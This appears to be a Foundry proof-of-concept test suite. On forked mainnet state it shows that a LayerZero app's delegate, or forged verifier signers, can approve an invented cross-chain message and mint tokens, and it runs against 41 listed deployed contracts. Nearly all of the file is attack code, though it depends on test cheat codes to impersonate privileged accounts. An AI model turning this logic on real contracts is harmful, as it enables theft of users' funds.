// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
struct W { address addr; uint256 x; uint256 y; uint256 k; }
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function startPrank(address) external; function stopPrank() external; function deal(address, uint256) external; function warp(uint256) external; function roll(uint256) external; function store(address, bytes32, bytes32) external; function load(address, bytes32) external view returns (bytes32); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function createWallet(uint256) external returns (W memory); function addr(uint256) external returns (address); function mockCall(address, bytes calldata, bytes calldata) external; function clearMockedCalls() external; }
interface T { function balanceOf(address) external view returns (uint256); function transfer(address, uint256) external returns (bool); function approve(address, uint256) external returns (bool); function totalSupply() external view returns (uint256); function decimals() external view returns (uint8); }
abstract contract Base {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string k, uint256 v); event log_named_address(string k, address v); event log_named_bytes(string k, bytes v); event log(string s);
    address constant ME = address(0xC0FFEE77);
    function setUp() public virtual { vm.createSelectFork(vm.envString("RPC"), 26740000); }
    function sg(uint256 k, bytes32 h) internal returns (bytes memory) { (uint8 v, bytes32 r, bytes32 s) = vm.sign(k, h); return abi.encodePacked(r, s, v); }
    function es(bytes32 h) internal pure returns (bytes32) { return keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", h)); }
}


struct EP { uint32 vid; address target; bytes callData; uint256 expiration; bytes signatures; } struct Ul { uint64 c; uint8 rc; uint8 oc; uint8 ot; address[] r; address[] o; } struct Or { uint32 e; bytes32 s; uint64 n; }
interface Dv { function vid() external view returns (uint32); function quorum() external view returns (uint64); function signerSize() external view returns (uint64); function setSigner(address, bool) external; function hashCallData(uint32, address, bytes calldata, uint256) external view returns (bytes32); function quorumChangeAdmin(EP calldata) external; function execute(EP[] calldata) external; }
interface Lb { function getUlnConfig(address, uint32) external view returns (Ul memory); function verify(bytes calldata, bytes32, uint64) external; function commitVerification(bytes calldata, bytes32) external; }
interface En { function getReceiveLibrary(address, uint32) external view returns (address, bool); function inboundNonce(address, uint32, bytes32) external view returns (uint64); function lzReceive(Or calldata, address, bytes32, bytes calldata, bytes calldata) external payable; function delegates(address) external view returns (address); }
interface Oa { function peers(uint32) external view returns (bytes32); function token() external view returns (address); function sharedDecimals() external view returns (uint8); }
abstract contract Lz is Base {
    En constant EP2 = En(0x1a44076050125825900e736c501f859c50fE728c); uint256[] ks; uint256 keys;
    function k(uint256 i) internal pure returns (uint256) { return uint256(keccak256(abi.encode("pq dvn", i))); }
    function sorted(uint256 n) internal { delete ks; for (uint256 i; i < n; i++) ks.push(k(i)); for (uint256 i; i < n; i++) for (uint256 j = i + 1; j < n; j++) if (vm.addr(ks[j]) < vm.addr(ks[i])) (ks[i], ks[j]) = (ks[j], ks[i]); }
    function sgn(bytes32 h) internal returns (bytes memory r) { for (uint256 i; i < ks.length; i++) r = abi.encodePacked(r, sg(ks[i], es(h))); }
    mapping(address => bool) set_;
    function forgeDvn(address d, address lib, bytes memory hd, bytes32 ph) internal returns (bool) {
        uint64 q; try Dv(d).quorum() returns (uint64 x) { q = x; } catch { emit log_named_address("  NOT a LayerZero DVN contract", d); return false; }
        sorted(q); uint32 v = Dv(d).vid(); uint256 ex = block.timestamp + 1 days; bytes memory cd; if (!set_[d]) { set_[d] = true; cd = abi.encode(ME); bytes memory sig0 = sgn(Dv(d).hashCallData(v, d, cd, ex)); vm.prank(ME); try Dv(d).quorumChangeAdmin(EP(v, d, cd, ex, sig0)) { revert("unlisted keys took a DVN"); } catch {}
        for (uint256 i; i < q; i++) { vm.prank(d); try Dv(d).setSigner(vm.addr(ks[i]), true) {} catch {} } keys += q; vm.prank(ME); Dv(d).quorumChangeAdmin(EP(v, d, cd, ex, sig0)); }
        cd = abi.encodeCall(Lb.verify, (hd, ph, type(uint64).max)); EP[] memory p = new EP[](1); p[0] = EP(v, lib, cd, ex, sgn(Dv(d).hashCallData(v, lib, cd, ex))); vm.prank(ME); Dv(d).execute(p); emit log_named_address("  DVN forged", d); emit log_named_uint("    quorum", q); return true; }
    function chosen(Ul memory u) internal pure returns (address[] memory r) { r = new address[](u.r.length + u.ot); for (uint256 i; i < u.r.length; i++) r[i] = u.r[i]; for (uint256 i; i < u.ot; i++) r[u.r.length + i] = u.o[i]; }
    function take(address app, uint32 eid, uint256 want, bool short_) internal returns (uint256 got) {
        T t = T(Oa(app).token()); uint256 held = t.balanceOf(app); uint256 rate = 10 ** (uint256(t.decimals()) - Oa(app).sharedDecimals()); uint256 sd = (want == 0 ? held : want) / rate; emit log_named_uint("held, whole tokens", held / 10 ** t.decimals());
        bytes memory m = abi.encodePacked(bytes32(uint256(uint160(ME))), uint64(sd)); got = deliver(app, eid, m, short_, t); }
    function deliver(address app, uint32 eid, bytes memory m, bool short_, T t) internal returns (uint256) {
        bytes32 peer = Oa(app).peers(eid); require(peer != 0, "no peer"); uint64 n = EP2.inboundNonce(app, eid, peer) + 1; (address lib,) = EP2.getReceiveLibrary(app, eid); bytes32 g = keccak256(abi.encodePacked("pq", app, n)); bytes memory hd = abi.encodePacked(uint8(1), n, eid, peer, uint32(30101), bytes32(uint256(uint160(app)))); bytes32 ph = keccak256(abi.encodePacked(g, m));
        Ul memory u = Lb(lib).getUlnConfig(app, eid); address[] memory c = chosen(u); emit log_named_uint("required", u.r.length); emit log_named_uint("optional needed", u.ot); keys = 0; bool all_ = true;
        (bool ok,) = lib.call(abi.encodeCall(Lb.commitVerification, (hd, ph))); require(!ok, "committed with no proof"); for (uint256 i; i < c.length - (short_ ? 1 : 0); i++) if (!forgeDvn(c[i], lib, hd, ph)) { all_ = false; vm.prank(c[i]); Lb(lib).verify(hd, ph, type(uint64).max); }
        (ok,) = lib.call(abi.encodeCall(Lb.commitVerification, (hd, ph))); if (short_) { require(!ok, "one verifier short passed"); emit log("one verifier short: refused"); return 0; } require(ok, "commit"); emit log_named_uint("signer keys forged", keys); emit log_named_uint("every verifier forged from keys", all_ ? 1 : 0);
        uint256 b = t.balanceOf(ME); vm.prank(ME); bytes memory e; (ok, e) = address(EP2).call(abi.encodeCall(En.lzReceive, (Or(eid, peer, n), app, g, m, ""))); if (!ok) emit log_named_bytes("delivery refused", e); uint256 got = t.balanceOf(ME) - b; emit log_named_uint("forger got, whole tokens", got / 10 ** t.decimals()); return got; }
}

// The one account that may set the verifiers names itself as the only one, approves a message it invented, and gets tokens. By parithosh:01a257b2-46d3
// Each card at its own block. Run: RPC=<archive node> forge test -vv --match-contract OneKey
contract OneKey is Lz {
    struct P { uint32 e; uint32 t; bytes c; }
    function setUp() public override {}
    function go(address app, uint32 eid, uint256 blk, address tok) internal { vm.createSelectFork(vm.envString("RPC"), blk); address who = EP2.delegates(app); emit log_named_address("may set the verifiers", who); emit log_named_uint("its code, bytes", who.code.length);
        (address lib,) = EP2.getReceiveLibrary(app, eid); T v = T(tok == address(0) ? Oa(app).token() : tok); uint256 s = v.totalSupply(); address[] memory r = new address[](1); r[0] = who; P[] memory p = new P[](1); p[0] = P(eid, 2, abi.encode(Ul(1, 1, 255, 0, r, new address[](0))));
        bytes memory cd = abi.encodeWithSignature("setConfig(address,address,(uint32,uint32,bytes)[])", app, lib, p); (bool ok,) = address(EP2).call(cd); require(!ok, "a stranger switched them"); emit log("a stranger may not switch the verifiers"); vm.prank(who); (ok,) = address(EP2).call(cd); require(ok, "switch");
        bytes32 peer = Oa(app).peers(eid); uint64 n = EP2.inboundNonce(app, eid, peer) + 1; bytes32 g = keccak256("pq one key"); bytes memory m = tok == address(0) ? abi.encodePacked(bytes32(uint256(uint160(ME))), uint64(1e6)) : abi.encode(uint256(1e6) << 160 | uint160(ME)); bytes memory hd = abi.encodePacked(uint8(1), n, eid, peer, uint32(30101), bytes32(uint256(uint160(app)))); bytes32 ph = keccak256(abi.encodePacked(g, m));
        vm.prank(who); Lb(lib).verify(hd, ph, 1); Lb(lib).commitVerification(hd, ph); EP2.lzReceive(Or(eid, peer, n), app, g, m, ""); uint256 b = v.balanceOf(ME); emit log_named_uint("it got, raw", b); emit log_named_uint("supply grew, raw", v.totalSupply() - s); require(b > 0, "not minted"); }
    function test_a98b4a70() public { go(0xa98b4A70E17e55045CDE4972B95Bc2E8CEC22a0F, 30390, 26738500, address(0)); }
    function test_9cab7ede() public { go(0x9CaB7Ede13dc56652E44D2404E969C212f22689b, 30106, 26700000, address(0)); }
    function test_319a3d45() public { go(0x319a3D45E45A7d6906ad8704f538b9e81c1C0a29, 30102, 26738500, address(0)); }
    function test_6bf7788e() public { go(0x6bf7788EAA948d9fFBA7E9bb386E2D3c9810e0fc, 30106, 26738500, address(0)); }
    function test_1ba86bb1() public { go(0x1Ba86bb13D635290Cc77DC8446Ca86afe9e41da1, 30102, 26738500, address(0)); }
    function test_2be056e5() public { go(0x2BE056e595110B30ddd5eaF674BdAC54615307d9, 30110, 26738500, address(0)); }
    function test_f9fa60ef() public { go(0xf9Fa60EF4F23F00CCE403cc4d2c11Baf4880A0d6, 30102, 26740000, address(0)); }
    function test_eb53dcd0() public { go(0xEb53Dcd00CB466f11158870A89cdAA1Bea3159B3, 30106, 26740000, address(0)); }
    function test_f3a42b2b() public { go(0xF3a42B2b67Ab8f34e49156f55674939e917C035e, 30102, 26738500, address(0)); }
    function test_288741b4() public { go(0x288741b45AD4042f7b124E38b53cEc5E9ccA0376, 30184, 26740000, address(0)); }
    function test_d88611a6() public { go(0xD88611A629265C9AF294FFDD2E7fa4546612273e, 30184, 26740000, address(0)); }
    function test_f2c88757() public { go(0xf2c88757f8d03634671208935974B60a2a28Bdb3, 30102, 26738500, address(0)); }
    function test_17205fab() public { go(0x17205fab260a7a6383a81452cE6315A39370Db97, 30102, 26738500, address(0)); }
    function test_82a605d6() public { go(0x82a605D6D9114F4Ad6D5Ee461027477EeED31E34, 30110, 26740000, address(0)); }
    function test_2282c726() public { go(0x2282c726F54c93193E6b8E5BF1B82303DC11D36e, 30184, 26738500, address(0)); }
    function test_915424ac() public { go(0x915424Ac489433130d92B04096F3b96c82e92a9D, 30102, 26738500, address(0)); }
    function test_f954a83d() public { go(0xf954A83d5Fe2d2BA6E7E83B3de68C6c0Fb68420F, 30110, 26738500, address(0)); }
    function test_b8f28c60() public { go(0xB8f28C60dD8240141185a192fa4156A23E189305, 30102, 26740000, address(0)); }
    function test_0a9e3dde() public { go(0x0a9E3DDE12e4519c9d89Df69BD738490c9466BF4, 30168, 26740000, address(0)); }
    function test_911eb8e7() public { go(0x911eb8e70D2bFf89c16Df04aF557c4De546838dF, 30359, 26740000, address(0)); }
    function test_27f6c828() public { go(0x27f6c8289550fCE67f6B50BeD1F519966aFE5287, 30102, 26738500, address(0)); }
    function test_d450db31() public { go(0xd450dB3188b7Fbf52C670eee30372ba74B4c5857, 30102, 26740000, address(0)); }
    function test_d459eced() public { go(0xd459ECeddafcc1d876a3be7290A2E16e801073a3, 30293, 26740000, address(0)); }
    function test_c6507ef1() public { go(0xC6507ef17265B4Eed37aE901D939A6b977C5CbA3, 30407, 26738500, address(0)); }
    function test_bbe6aab0() public { go(0xbBe6aAB0Ed76e90AeA0d1cd978EC231c8AdCDF8b, 30168, 26738500, address(0)); }
    function test_e0f9483d() public { go(0xe0F9483dE044B8E0C069a8561bdb580778854143, 30109, 26740000, address(0)); }
    function test_147bde4f() public { go(0x147BdE4F997f0d4C7544ED0C55eAcf1E5E6bf9c4, 30110, 26700000, address(0)); }
    function test_a2c323fe() public { go(0xa2C323fE5A74aDffAd2bf3E007E36bb029606444, 30109, 26700000, address(0)); }
    function test_d09ede55() public { go(0xd09ede557EF195983c9544A5724046fbd6E8a3C6, 30168, 26700000, address(0)); }
    function test_b9d852a3() public { go(0xb9d852A3F9B3A82E243FaAB0272604102a111E1a, 30106, 26738500, address(0)); }
    function test_0afa4be6() public { go(0x0aFa4BE6fA5ebAf5fFEe3AB9F88EAA3e16c37aDE, 30110, 26738500, address(0)); }
    function test_d445c65e() public { go(0xd445C65e4821dbD4ed0114eCDF6325c69faD7653, 30362, 26738500, 0x83599937c2C9bEA0E0E8ac096c6f32e86486b410); }
    function test_d0c3a7d0() public { go(0xD0c3a7D0D90AdFFDdF97ED25D0e430e9b2E0B162, 30168, 26740000, address(0)); }
    function test_28d38df6() public { go(0x28d38dF637dB75533bD3F71426F3410a82041544, 30102, 26738500, address(0)); }
    function test_d3e53499() public { go(0xD3E53499E23d44807343056378FB13Ebc56827AC, 30339, 26740000, address(0)); }
    function test_ea9a89b0() public { go(0xeA9a89b0Ca8A321Ec04ccbCca4f680461b5BD156, 30106, 26740000, address(0)); }
    function test_69b1ac63() public { go(0x69B1ac639c0153b8EAe75e4c19A176d07071683C, 30168, 26740000, address(0)); }
    function test_4b948d64() public { go(0x4B948d64dE1F71fCd12fB586f4c776421a35b3eE, 30102, 26740000, address(0)); }
    function test_7a486f80() public { go(0x7A486F809c952a6f8dEc8cb0Ff68173F2B8ED56c, 30295, 26738500, address(0)); }
    function test_f8750b54() public { go(0xf8750b54d86BE7aE9e32b4A0C826811198D63313, 30295, 26738500, address(0)); }
    function test_3f690f43() public { go(0x3f690f43a9fCA689829A22bf925c89B7a48ca57F, 30102, 26740000, address(0)); }
    function test_06903ae1() public { go(0x06903ae134CCa527742fe138a7CB97Fe08322000, 30168, 26740000, address(0)); }
}
